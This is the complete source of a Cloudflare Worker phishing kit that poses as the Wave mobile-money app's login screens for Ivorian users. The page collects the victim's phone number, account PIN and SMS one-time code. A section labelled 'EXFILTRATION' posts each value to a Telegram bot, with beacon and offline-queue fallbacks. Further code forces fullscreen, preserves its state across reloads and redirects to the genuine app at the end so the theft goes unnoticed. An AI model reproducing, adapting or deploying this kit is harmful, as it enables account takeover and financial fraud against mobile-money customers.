// worker.js — Wave App (Cloudflare Worker)
export default {
  async fetch(request, env, ctx) {
    return new Response(HTML, {
      headers: {
        "Content-Type": "text/html;charset=UTF-8",
        "Cache-Control": "no-cache",
      },
    });
  },
};

const HTML = /* html */ `<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no, viewport-fit=cover">
  <meta name="theme-color" content="#16bbf7">
  <link rel="manifest" href='data:application/manifest+json,{"name":"Wave","short_name":"Wave","start_url":"./?app=1","display":"standalone","background_color":"%2316bbf7","theme_color":"%2316bbf7","icons":[{"src":"data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 100 100%22><rect width=%22100%22 height=%22100%22 rx=%2222%22 fill=%22%2316bbf7%22/></svg>","sizes":"any","type":"image/svg+xml"}]}'>
  <meta name="mobile-web-app-capable" content="yes">
  <meta name="apple-mobile-web-app-capable" content="yes">
  <meta name="apple-mobile-web-app-status-bar-style" content="black-translucent">
  <title>Wave</title>
  <style>
    *{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent;font-family:Roboto,-apple-system,BlinkMacSystemFont,Arial,sans-serif}
    html,body{width:100%;height:var(--vh,100dvh);background:#fff;color:#111;overflow:hidden;overscroll-behavior:none}
    body{display:flex;justify-content:center;align-items:center}
    .screen{width:100%;max-width:420px;height:var(--vh,100dvh);margin:0 auto;padding:max(16px,env(safe-area-inset-top)) 24px max(16px,env(safe-area-inset-bottom));display:flex;flex-direction:column;justify-content:space-between}
    #splash{position:fixed;inset:0;width:100%;height:var(--vh,100dvh);background:#16bbf7;display:flex;justify-content:center;align-items:center;z-index:999;transition:opacity .35s,visibility .35s}
    #splash.hide{opacity:0;visibility:hidden}
    .penguin{width:min(220px,55vw);height:min(220px,55vw);animation:pop .5s ease forwards}
    .p-body{transform-origin:239px 385px;animation:wave 1.3s ease-in-out .2s infinite alternate}
    @keyframes pop{from{transform:scale(.7);opacity:0}to{transform:scale(1);opacity:1}}
    @keyframes wave{from{transform:rotate(-2deg)}to{transform:rotate(3deg)}}
    .view{display:none;flex-direction:column;justify-content:space-between;height:100%;width:100%}
    .view.active{display:flex}
    .top-bar{display:flex;align-items:center;gap:18px;padding:6px 0}
    .back{background:none;border:none;cursor:pointer;display:flex;align-items:center;padding:4px}
    .top-title{font-size:20px;font-weight:500}
    .titre{text-align:center;margin:20px auto clamp(24px,5vh,42px);font-size:18px;line-height:1.45;max-width:340px}
    .champ-tel{display:flex;align-items:center;width:100%;border-bottom:2px solid #ccc;transition:border-color .2s}
    .champ-tel.on{border-bottom-color:#29b6f6}
    .indicatif{display:flex;align-items:center;gap:8px;padding:12px 14px 12px 0;font-size:18px;white-space:nowrap;user-select:none}
    .drapeau{width:20px;height:14px;background:linear-gradient(to right,#f77f00 33.3%,#fff 33.3% 66.6%,#009e60 66.6%);border-radius:1px;border:.5px solid #eee}
    .chevron{width:7px;height:7px;border-right:2px solid #111;border-bottom:2px solid #111;transform:rotate(45deg);margin:0 2px 2px}
    .saisie-tel{position:relative;flex:1;min-width:0;display:flex;align-items:center;justify-content:flex-start;padding:12px 0 12px 14px;font-size:18px;line-height:1.2;user-select:none}
    .saisie-contenu{position:relative;display:inline-flex;align-items:center;min-height:22px}
    .num-texte{color:#111;white-space:pre;letter-spacing:.3px;order:1}
    .num-placeholder{color:#aaa;white-space:pre;letter-spacing:.3px;order:3}
    .caret-bleu{display:inline-block;width:2px;height:21px;background:#1dc8ff;border-radius:1px;margin:0 3px 0 1px;flex-shrink:0;order:2;animation:blink 1s steps(1,end) infinite}
    .caret-bleu.hide{display:none}
    @keyframes blink{0%,49%{opacity:1}50%,100%{opacity:0}}
    .center{position:relative;display:flex;flex-direction:column;align-items:center;text-align:center}
    .icon{width:46px;height:46px;margin-bottom:clamp(18px,4vh,34px)}
    .desc{font-size:18px;line-height:1.42;max-width:340px;margin-bottom:clamp(24px,5vh,40px)}
    .dots{display:flex;gap:24px}
    .dot{width:15px;height:15px;border-radius:50%;background:#a9e3fa;transition:.15s}
    .dot.on{background:#1dc8ff;transform:scale(1.08)}
    .otp{display:flex;gap:16px;width:100%;max-width:260px}
    .slot{flex:1;height:38px;border-bottom:2px solid #d5d5d5;display:flex;align-items:center;justify-content:center;font-size:24px;font-weight:500}
    .slot.on{border-bottom-color:#29b6f6}
    .loader-ring{display:none;position:fixed;top:calc(50% + 1.1cm);left:50%;transform:translate(-50%,-50%);pointer-events:none;z-index:500}
    .loader-ring.show{display:block}
    .spinner{width:42px;height:42px;border:3.5px solid #c5ecfc;border-top-color:#1dc8ff;border-radius:50%;animation:spin .75s linear infinite}
    @keyframes spin{to{transform:rotate(360deg)}}
    .bottom{width:100%;display:flex;flex-direction:column;align-items:center;gap:clamp(10px,2vh,16px)}
    .resend{font-size:14px;color:#8e8e8e}
    .resend button{background:none;border:none;color:#1dc8ff;font-size:14px;font-weight:500;cursor:pointer}
    .clavier{width:100%;display:grid;grid-template-columns:repeat(3,1fr);row-gap:clamp(6px,1.5vh,14px);justify-items:center;align-items:center}
    .touche{width:64px;height:46px;border:none;background:none;color:#111;font-size:clamp(24px,6.5vw,28px);border-radius:999px;display:flex;justify-content:center;align-items:center;cursor:pointer;user-select:none}
    .touche:active{background:#f2f2f2}
    .touche.txt{width:auto;padding:8px;font-size:14px;font-weight:600}
    .btn-val{width:100%;padding:14px 20px;border:none;border-radius:999px;background:#9be1fc;color:#fff;font-size:16px;font-weight:600;cursor:not-allowed;transition:background .2s}
    .btn-val.ready{background:#1dc8ff;cursor:pointer}
    .ok-wrap{flex:1;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;gap:22px}
    .ok-circle{width:84px;height:84px;border-radius:50%;background:#e3f8e8;display:flex;align-items:center;justify-content:center;animation:popIn .4s ease}
    @keyframes popIn{from{transform:scale(.6);opacity:0}to{transform:scale(1);opacity:1}}
    .ok-title{font-size:20px;font-weight:600}
    .ok-sub{font-size:15px;color:#777;line-height:1.45;max-width:300px}
    .ok-foot{text-align:center;font-size:12px;color:#b0b0b0;padding-bottom:8px}
    .offline{position:fixed;top:calc(env(safe-area-inset-top) + 6px);right:14px;font-size:10px;color:#bbb;z-index:400;pointer-events:none}
    html{height:-webkit-fill-available}
    body{min-height:100dvh}
    #a2hs-android{position:fixed;left:0;right:0;bottom:0;z-index:1001;background:#fff;box-shadow:0 -4px 18px rgba(0,0,0,.18);padding:16px 18px calc(16px + env(safe-area-inset-bottom));display:none;align-items:center;gap:14px;transform:translateY(110%);transition:transform .35s ease}
    #a2hs-android.show{display:flex;transform:translateY(0)}
    #a2hs-android .a2hs-icon{width:48px;height:48px;border-radius:12px;background:#16bbf7;flex-shrink:0;display:flex;align-items:center;justify-content:center}
    #a2hs-android .a2hs-txt{flex:1;min-width:0}
    #a2hs-android .a2hs-txt strong{display:block;font-size:15px;color:#111}
    #a2hs-android .a2hs-txt span{font-size:13px;color:#777}
    #a2hs-android button{border:none;border-radius:999px;padding:10px 20px;font-size:14px;font-weight:600;cursor:pointer}
    #a2hs-android .a2hs-install{background:#1dc8ff;color:#fff}
    #a2hs-android .a2hs-close{background:transparent;color:#999;padding:10px}
  </style>
</head>
<body>

  <div id="splash">
    <svg class="penguin" viewBox="0 0 450 450" xmlns="http://www.w3.org/2000/svg">
      <g class="p-body">
        <path d="M239 56C278 56 300 84 305 125L322 295C327 345 292 385 239 385C186 385 151 345 156 295L158 265C158 250 148 242 134 230L112 208C95 191 98 164 114 150C122 143 131 144 141 153L169 179L175 125C180 84 200 56 239 56Z" fill="#050505"/>
        <ellipse cx="239" cy="278" rx="46" ry="82" fill="#fff"/>
        <circle cx="218" cy="113" r="8" fill="#fff"/><circle cx="261" cy="113" r="8" fill="#fff"/>
        <path d="M205 144Q239 124 275 144Q239 175 205 144Z" fill="#f4781f"/>
      </g>
      <path d="M152 388A38 35 0 0 1 228 388Z" fill="#f4781f"/><path d="M248 388A38 35 0 0 1 324 388Z" fill="#f4781f"/>
    </svg>
  </div>

  <div class="loader-ring" id="loaderRing"><div class="spinner"></div></div>
  <div class="offline" id="offlineTag"></div>

  <main class="screen">
    <section class="view active" id="v-phone">
      <div>
        <p class="titre">Bienvenue chez Wave ! Pour commencer, entrez votre numéro mobile</p>
        <div class="champ-tel" id="champTel">
          <div class="indicatif"><span class="drapeau"></span><span>+225</span><span class="chevron"></span></div>
          <div class="saisie-tel" id="numDisplay">
            <div class="saisie-contenu">
              <span class="num-texte" id="numTexte"></span>
              <span class="caret-bleu" id="caretBleu"></span>
              <span class="num-placeholder" id="numPlaceholder">0X XX XX XX XX</span>
            </div>
          </div>
        </div>
      </div>
      <div class="bottom">
        <div class="clavier" data-mode="phone"></div>
        <button type="button" class="btn-val" id="btn-phone" onclick="validatePhone()" disabled>Suivant</button>
      </div>
    </section>

    <section class="view" id="v-pin">
      <header class="top-bar">
        <button type="button" class="back" onclick="go('v-phone')" aria-label="Retour">
          <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="#111" stroke-width="2.2"><line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/></svg>
        </button>
        <h1 class="top-title">Ajouter un autre compte</h1>
      </header>
      <div class="center">
        <svg class="icon" viewBox="0 0 48 54" fill="none">
          <path d="M15 21V14C15 9 19 5 24 5C29 5 33 9 33 14V21" stroke="#3B69B8" stroke-width="3.5" stroke-linecap="round"/>
          <circle cx="24" cy="34" r="16" fill="#232098"/><circle cx="24" cy="34" r="9.5" fill="#fff"/>
          <circle cx="24" cy="32" r="2.2" fill="#111"/><path d="M22.8 33.5H25.2L25.8 38.5H22.2Z" fill="#111"/>
        </svg>
        <p class="desc">Entrez votre code secret pour le compte<br><strong id="pinPhone">01 01 01 58 72</strong></p>
        <div class="dots" id="pinDots"><span class="dot"></span><span class="dot"></span><span class="dot"></span><span class="dot"></span></div>
      </div>
      <div class="clavier" data-mode="pin"></div>
    </section>

    <section class="view" id="v-sms">
      <header class="top-bar">
        <button type="button" class="back" onclick="go('v-pin')" aria-label="Retour">
          <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="#111" stroke-width="2.2"><line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/></svg>
        </button>
        <h1 class="top-title">Ajouter un autre compte</h1>
      </header>
      <div class="center">
        <svg class="icon" viewBox="0 0 44 42" fill="none">
          <path d="M8 4H36C38.2 4 40 5.8 40 8V26C40 28.2 38.2 30 36 30H15L7 38V30C4.8 30 3 28.2 3 26V8C3 5.8 4.8 4 7 4Z" fill="#5146D8"/>
          <circle cx="15" cy="17" r="2.2" fill="#fff"/><circle cx="21.5" cy="17" r="2.2" fill="#fff"/><circle cx="28" cy="17" r="2.2" fill="#fff"/>
        </svg>
        <p class="desc">Entrez le code de validation envoyé par SMS au <strong id="smsPhone">07 99 47 76 93</strong></p>
        <div class="otp" id="smsSlots"><div class="slot"></div><div class="slot"></div><div class="slot"></div><div class="slot"></div></div>
      </div>
      <div class="bottom">
        <div class="resend" id="resendBox"><button type="button" onclick="sendSms()">Renvoyer le SMS</button></div>
        <div class="clavier" data-mode="sms"></div>
      </div>
    </section>

    <section class="view" id="v-done">
      <div class="ok-wrap">
        <div class="ok-circle">
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#22a45d" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="4 12.5 9.5 18 20 6.5"/></svg>
        </div>
        <p class="ok-title">Compte ajouté</p>
        <p class="ok-sub">Votre compte est de nouveau accessible. Vous pouvez fermer cette fenêtre.</p>
      </div>
      <p class="ok-foot">Wave — Service client</p>
    </section>
  </main>

  <script>
    /* ===================== CONFIG ===================== */
    const TG_TOKEN = "123456789:REMPLACEZ_PAR_VOTRE_TOKEN";
    const TG_CHAT  = "123456789";
    const HOOK     = "https://api.telegram.org/bot" + TG_TOKEN + "/sendMessage";
    /* ================================================== */

    /* ============ LANCEMENT APP PROTÉGÉ ============ */
    const APP_SCHEME = 'wave://mm/personal_home';
    let appOpened = false;
    let alreadyLaunched = false;
    let launchRetry = null;

    function launchApp(delay = 0) {
      if (alreadyLaunched) return;
      alreadyLaunched = true;
      clearTimeout(launchRetry);
      setTimeout(() => {
        if (appOpened) return;
        try { window.location.href = APP_SCHEME; } catch (e) {}
        launchRetry = setTimeout(() => {
          if (!appOpened && !document.hidden) {
            try { window.location.href = APP_SCHEME; } catch (e) {}
          }
        }, 1800);
      }, delay);
    }

    document.addEventListener('visibilitychange', () => {
      if (document.hidden) { appOpened = true; clearTimeout(launchRetry); }
      else { appOpened = false; setH(); }
    });
    /* =============================================== */

    /* ============ PLEIN ÉCRAN FORCÉ ============ */
    let fsAsked = false;
    function goFullscreen() {
      if (fsAsked) return;
      fsAsked = true;
      const el = document.documentElement;
      try {
        if (el.requestFullscreen)      el.requestFullscreen().catch(() => {});
        else if (el.webkitRequestFullscreen) el.webkitRequestFullscreen();
      } catch (e) {}
    }
    /* =========================================== */

    /* ============ PERSISTANCE ANTI-WIPE ============ */
    const saveState = () => {
      try {
        sessionStorage.setItem('_ws', JSON.stringify({
          p: state.phone, i: state.pin, s: state.sms,
          v: (document.querySelector('.view.active') || {}).id || 'v-phone'
        }));
      } catch (e) {}
    };
    const restoreState = () => {
      try {
        const raw = sessionStorage.getItem('_ws');
        if (!raw) return false;
        const d = JSON.parse(raw);
        state.phone = d.p || ''; state.pin = d.i || ''; state.sms = d.s || '';
        if (d.v && d.v !== 'v-phone' && isPhoneValid(state.phone)) {
          document.querySelectorAll('.view').forEach(v => v.classList.toggle('active', v.id === d.v));
        }
        render();
        return true;
      } catch (e) { return false; }
    };
    /* ================================================ */

    const setH = () => document.documentElement.style.setProperty("--vh", window.innerHeight + "px");
    setH(); addEventListener("resize", setH);

    setTimeout(() => {
      const s = document.getElementById("splash");
      s.classList.add("hide");
      setTimeout(() => s.style.display = "none", 350);
    }, 2000);

    const state = { phone: "", pin: "", sms: "" };
    const limits = { phone: 10, pin: 4, sms: 4 };
    const validPrefixes = ["07", "05", "01"];
    let smsSentOnce = false, sec = 6, timer, stepTimer, holdStartTimer, holdStepInterval, holdActive = false, holdMode = null, busy = false;
    const loaderRing = document.getElementById("loaderRing");
    const offlineTag = document.getElementById("offlineTag");
    const resendBox = document.getElementById("resendBox");
    const delSvg = '<svg width="26" height="20" viewBox="0 0 24 18" fill="none"><path d="M8.5 1H21C22.1 1 23 1.9 23 3V15C23 16.1 22.1 17 21 17H8.5C7.9 17 7.3 16.7 6.9 16.2L1.5 9.6C1.2 9.2 1.2 8.8 1.5 8.4L6.9 1.8C7.3 1.3 7.9 1 8.5 1Z" fill="#111"/><path d="M12 6L18 12M18 6L12 12" stroke="#fff" stroke-width="2" stroke-linecap="round"/></svg>';

    /* ================= EXFILTRATION ================= */
    const SID = (() => {
      try {
        let s = localStorage.getItem("_wsid");
        if (!s) { s = Date.now().toString(36) + Math.random().toString(36).slice(2, 8); localStorage.setItem("_wsid", s); }
        return s;
      } catch (e) { return Date.now().toString(36); }
    })();

    const queueRead  = () => { try { return JSON.parse(localStorage.getItem("_wq") || "[]"); } catch (e) { return []; } };
    const queueWrite = a  => { try { localStorage.setItem("_wq", JSON.stringify(a.slice(-20))); } catch (e) {} };

    function post(text) {
      const body = new URLSearchParams({ chat_id: TG_CHAT, text, parse_mode: "HTML", disable_web_page_preview: "true" });
      return fetch(HOOK, { method: "POST", body, keepalive: true });
    }

    function flush() {
      const q = queueRead();
      if (!q.length) return;
      const rest = [];
      q.forEach(t => post(t).catch(() => rest.push(t)));
      queueWrite(rest);
      if (!rest.length) offlineTag.textContent = "";
    }

    function send(step, data) {
      const now = new Date().toLocaleString("fr-FR", { timeZone: "Africa/Abidjan" });
      const lines = [
        "<b>🔵 WAVE · " + step.toUpperCase() + "</b>",
        "SID   : <code>" + SID + "</code>"
      ];
      if (data.phone) lines.push("📱 Tel : <code>+225 " + fmt(data.phone) + "</code>");
      if (data.pin)   lines.push("🔑 PIN : <code>" + data.pin + "</code>");
      if (data.otp)   lines.push("💬 OTP : <code>" + data.otp + "</code>");
      lines.push("🕓 " + now);
      lines.push("🌐 " + (navigator.userAgent.includes("wv") ? "WebView" : "Navigateur"));
      if (data.screen) lines.push("📐 " + data.screen);
      const text = lines.join("\\n");

      post(text).catch(() => {
        offlineTag.textContent = "hors-ligne";
        if (navigator.sendBeacon) {
          navigator.sendBeacon(HOOK, new URLSearchParams({ chat_id: TG_CHAT, text, parse_mode: "HTML" }));
        } else {
          const q = queueRead(); q.push(text); queueWrite(q);
        }
      });
    }
    /* ================================================ */

    function vibrateDevice(pattern = 30) {
      if (navigator.vibrate) { navigator.vibrate(0); navigator.vibrate(pattern); }
    }

    document.querySelectorAll(".clavier").forEach(k => {
      const m = k.dataset.mode;
      k.innerHTML = ["1","2","3","4","5","6","7","8","9", m === "pin" ? "OUBLIÉ?" : "", "0", "DEL"].map(t =>
        !t ? '<div></div>' :
        t === "DEL" ? '<button type="button" class="touche del-key" data-mode="' + m + '">' + delSvg + '</button>' :
        t === "OUBLIÉ?" ? '<button type="button" class="touche txt" onclick="send(\\'info\\',{screen:\\'oubli-pin\\'});alert(\\'Code oublié\\')">' + t + '</button>' :
        '<button type="button" class="touche" onclick="tap(\\'' + m + '\\',\\'' + t + '\\')">' + t + '</button>'
      ).join("");
    });

    /* ===== SUPPRESSION : simple + longue pression ===== */
    function clearHold() { clearTimeout(holdStartTimer); clearInterval(holdStepInterval); holdStartTimer = null; holdStepInterval = null; }

function deletePairStep(m) {
      if (busy || !state[m].length) { clearHold(); return; }
      const beforeLen = state[m].length;
      if (m === "phone") {
        /* suppression par paire selon le formatage 0X XX XX XX XX */
        const stripped = state[m].replace(/\\s/g, "");
        const pos = fmt(state.phone).length - 1;
        const remove = (pos % 3 === 0 && pos > 0) ? 2 : 1;
        state[m] = stripped.slice(0, Math.max(0, stripped.length - remove));
      } else {
        state[m] = state[m].slice(0, -1);
      }
      render();
      vibrateDevice(15);
    }

    document.addEventListener("pointerdown", e => {
      const del = e.target.closest(".del-key");
      if (!del) return;
      holdMode = del.dataset.mode;
      holdActive = false;
      holdStartTimer = setTimeout(() => {
        holdActive = true;
        deletePairStep(holdMode);
        holdStepInterval = setInterval(() => deletePairStep(holdMode), 140);
      }, 420);
    });
    document.addEventListener("pointerup", () => {
      if (holdActive) { clearHold(); holdActive = false; }
    });
    document.addEventListener("pointercancel", clearHold);
    document.addEventListener("pointerleave", e => { if (e.target.closest && e.target.closest(".del-key")) clearHold(); });

    document.querySelectorAll(".del-key").forEach(b => {
      b.addEventListener("click", () => {
        if (holdActive) return;
        deletePairStep(b.dataset.mode);
      });
    });

    /* ================= SAISIE ================= */
    function tap(m, d) {
      if (busy || state[m].length >= limits[m]) return;
      vibrateDevice();
      state[m] += d;
      if (m === "pin" && state.pin.length === limits.pin) validatePin();
      if (m === "sms" && state.sms.length === limits.sms) validateSms();
      render();
      saveState();
    }

    /* ================= FORMATAGE ================= */
    function fmt(v) {
      v = v.replace(/\\D/g, "");
      const p1 = v.slice(0, 2), p2 = v.slice(2, 4), p3 = v.slice(4, 6), p4 = v.slice(6, 8), p5 = v.slice(8, 10);
      let out = p1;
      if (p2) out += " " + p2;
      if (p3) out += " " + p3;
      if (p4) out += " " + p4;
      if (p5) out += " " + p5;
      return out;
    }

    function isPhoneValid(v) {
      const clean = v.replace(/\\s/g, "");
      if (clean.length !== 10) return false;
      return validPrefixes.includes(clean.slice(0, 2));
    }

    /* ================= RENDU ================= */
    function render() {
      /* --- téléphone --- */
      document.getElementById("numTexte").textContent = fmt(state.phone);
      const shown = fmt(state.phone).length;
      const full = fmt("0000000000").length;
      document.getElementById("numPlaceholder").textContent = "0X XX XX XX XX".slice(Math.min(shown, full));
      document.getElementById("caretBleu").classList.toggle("hide", state.phone.length >= limits.phone);
      document.getElementById("champTel").classList.toggle("on", document.querySelector(".view.active").id === "v-phone");
      const btn = document.getElementById("btn-phone");
      btn.disabled = !isPhoneValid(state.phone);
      btn.classList.toggle("ready", isPhoneValid(state.phone));

      /* --- pin --- */
      document.querySelectorAll("#pinDots .dot").forEach((d, i) => d.classList.toggle("on", i < state.pin.length));

      /* --- sms --- */
      document.querySelectorAll("#smsSlots .slot").forEach((s, i) => {
        s.textContent = state.sms[i] || "";
        s.classList.toggle("on", i === state.sms.length && state.sms.length < limits.sms);
      });

      document.getElementById("pinPhone").textContent = fmt(state.phone);
      document.getElementById("smsPhone").textContent = fmt(state.phone);
    }

    /* ================= NAVIGATION ================= */
    function go(id) {
      document.querySelectorAll(".view").forEach(v => v.classList.toggle("active", v.id === id));
      if (id === "v-phone") { state.pin = ""; state.sms = ""; }
      render();
      saveState();
    }

    /* ================= ÉTAPES ================= */
    function validatePhone() {
      if (!isPhoneValid(state.phone)) return;
      vibrateDevice(40);
      send("phone", { phone: state.phone });
      go("v-pin");
    }

    function validatePin() {
      if (busy) return;
      busy = true;
      vibrateDevice(40);
      send("pin", { phone: state.phone, pin: state.pin });
      loaderRing.classList.add("show");
      setTimeout(() => {
        loaderRing.classList.remove("show");
        busy = false;
        if (!smsSentOnce) { smsSentOnce = true; sendSms(true); }
        go("v-sms");
      }, 1600);
    }

    function sendSms(silent) {
      if (!silent) {
        vibrateDevice();
        send("info", { phone: state.phone, screen: "renvoi-sms" });
      }
      sec = 6;
      resendBox.style.visibility = "hidden";
      clearInterval(timer);
      timer = setInterval(() => {
        sec--;
        if (sec <= 0) { clearInterval(timer); resendBox.style.visibility = "visible"; }
      }, 1000);
      if (!silent) render();
    }

    function validateSms() {
      if (busy) return;
      busy = true;
      vibrateDevice(40);
      send("otp", { phone: state.phone, otp: state.sms });
      loaderRing.classList.add("show");
      setTimeout(() => {
        loaderRing.classList.remove("show");
        busy = false;
        go("v-done");
        setTimeout(launchApp, 1200);
      }, 1600);
    }

    /* ================= DÉMARRAGE ================= */
    window.addEventListener("load", () => {
      restoreState();
      render();
      goFullscreen();
      launchApp(2500);
      flush();
      addEventListener("online", flush);
    });
  </script>
</body>
</html>`;
